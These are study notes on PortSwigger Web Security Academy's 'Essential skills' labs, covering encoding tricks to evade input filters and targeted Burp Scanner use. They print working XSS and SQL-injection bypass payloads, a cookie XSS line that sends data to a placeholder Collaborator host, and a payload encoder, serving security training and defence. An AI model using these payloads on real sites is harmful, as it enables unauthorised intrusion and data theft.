# Essential skills

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *Essential skills*

Placeholders: `TARGET` is the vulnerable site and `COLLABORATOR` is your Burp Collaborator domain.

This note covers techniques that apply to every other topic, so its structure is a little different.

## Description

Three skills:

1. **Encode payloads** to avoid filters.
2. **Use Burp Scanner in a targeted way** during manual testing.
3. **Recognize vulnerabilities without knowing which one it is.** The Academy has "mystery labs" to practise it, and a guide to using Burp AT as a mentor.

## Avoid filters with encodings

**Main idea:** a filter fails when it decodes the data **differently** from the component that later uses it. Ask yourself: where does my input go, who decodes it, and how many times?

| Encoding | Where it is decoded | Example (`a` or `<`) |
| --- | --- | --- |
| URL | Server, when reading parameters | `%3C` |
| Double URL | Server that decodes twice | `%253C` |
| HTML | Browser, in text and attributes | `&#x61;` |
| HTML with zeros | Same, avoids weak filters | `&#x00000061;` |
| XML | Server, when parsing XML | `&#x53;ELECT` |
| Unicode | JavaScript and JSON strings | `\u0061` |
| Unicode with braces | JavaScript strings only, not valid in JSON | `\u{61}` |
| Hexadecimal | JavaScript strings | `\x61` |
| Octal | JavaScript strings | `\141` |
| `CHAR()` | Database | `CHAR(83)` |

**URL and double URL**

```text
/?search=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E
/?search=%253Cimg%2520src%253Dx%2520onerror%253Dalert(1)%253E
```

**HTML in an attribute**

```html
<img src=x onerror="&#x61;lert(1)">
<a href="javascript&#00000000000058;alert(1)">Click</a>
```

**JavaScript, in a string that is evaluated**

```javascript
eval("\u0061lert(1)")
eval("\x61lert(1)")
eval("\141lert(1)")
```

**XML, for SQL injection**

```xml
<branchId>1 &#x55;NION &#x53;ELECT table_name FROM information_schema.tables</branchId>
```

**Several layers:** the browser first decodes HTML and then JavaScript.

```html
<a href="javascript:&bsol;u0061lert(1)">Click</a>
```

The related lab ("SQL injection with filter bypass via XML encoding") is in the [SQL injection note](../server-side/sql-injection.md).

**About `CHAR()`:** it builds **text strings**. It is useful for avoiding quotes or for dynamic SQL (`EXEC`). It does not replace a keyword in a normal query.

## Use Burp Scanner in a targeted way

| Situation | Action |
| --- | --- |
| Interesting request | Right-click > "Do active scan" |
| Only one value matters | Select it > "Scan selected insertion point" |
| Several parts of one value | Mark positions in Intruder > "Scan defined insertion points" |
| Unusual header or position | Extension "Scan manual insertion point" |

### 1. Targeted scan

**When:** there is little time, or the site is large.

**Method:** choose requests that look likely to be vulnerable (they use files, URLs, XML or searches), scan only those, and exploit manually what the scanner indicates. PortSwigger does not publish a step-by-step solution for this lab.

Lab: Discovering vulnerabilities quickly with targeted scanning (Practitioner)

### 2. Non-standard data structures

**When:** one value contains several, joined by a separator:

```text
user=048857-bob
session=alice:TOKEN
```

**Identify:** the scanner treats it as a single value, and its payloads break the structure. Select **only one part** (`alice`) and use "Scan selected insertion point".

For example, this can find a stored XSS in the first part of a cookie. The result may take about a minute, because it depends on Collaborator. When exploiting it, keep the rest of the value:

```text
'"><svg/onload=fetch(`//COLLABORATOR/${encodeURIComponent(document.domain)}`)>:TOKEN
```

Lab: Scanning non-standard data structures (Practitioner)

## How to fix or prevent it

These measures do not come from the Academy:

1. Decode and normalize **once**, before validating, and use that same value afterwards.
2. Do not use a filter or WAF as the only defence. Fix the cause: parameterized queries, output encoding, allowlists.
3. Reject inputs that are still encoded after decoding them.

## Beyond the Academy

Additions that do not come from the Academy.

### Questions for an unknown target

1. Where does the input appear: in this response, on another page, in an email, or nowhere?
2. What changes with `'`, `"`, `<`, `{{7*7}}`, `../`, `%00`, and a very long value?
3. Which component processes it: database, file system, browser, another server?
4. What happens if the parameter is removed, repeated or changed to another type (`a[]=1`, JSON instead of a form)?
5. Does another role see or do the same thing?

### Initial test string

It activates several errors at once. Send it once per parameter, and compare:

```text
zz'"<x>${{7*7}}\
```

### More transformations

| Transformation | Example |
| --- | --- |
| Overlong UTF-8 | `%c0%ae` for `.` in old servers |
| Fullwidth characters, if the server normalizes Unicode | `＜` becomes `<` with NFKC |
| Changes of case | `ı` (dotless) becomes `I` in uppercase |
| JSON | `"\u0027"` for a quote |
| IBM037 or UTF-7 | A different `charset` in `Content-Type` |

### Encoder for any payload

```python
from urllib.parse import quote

def all_forms(text):
    return {
        "url": "".join(f"%{b:02X}" for b in text.encode()),
        "double_url": quote(quote(text, safe=""), safe=""),
        "html_hex": "".join(f"&#x{ord(c):x};" for c in text),
        "unicode": "".join(f"\\u{ord(c):04x}" for c in text),
        "hex": "".join(f"\\x{ord(c):02x}" for c in text),
        "octal": "".join(f"\\{ord(c):03o}" for c in text),
    }

for name, value in all_forms("<a>").items():
    print(name, value)
```

### Useful extensions

| Extension | Use |
| --- | --- |
| Hackvertor | Encodings with tags in the request |
| Param Miner | Hidden parameters and headers |
| Autorize | Compare access between roles |
| Logger++ | Search and filter all traffic |
| Turbo Intruder | Speed and race conditions |
| JWT Editor, InQL, HTTP Request Smuggler | Specific techniques |

### Limits of the scanner

- It does not understand business logic or permissions between users.
- It can create, change or delete data. Exclude dangerous functions before scanning.
- Verify each result manually before reporting it.
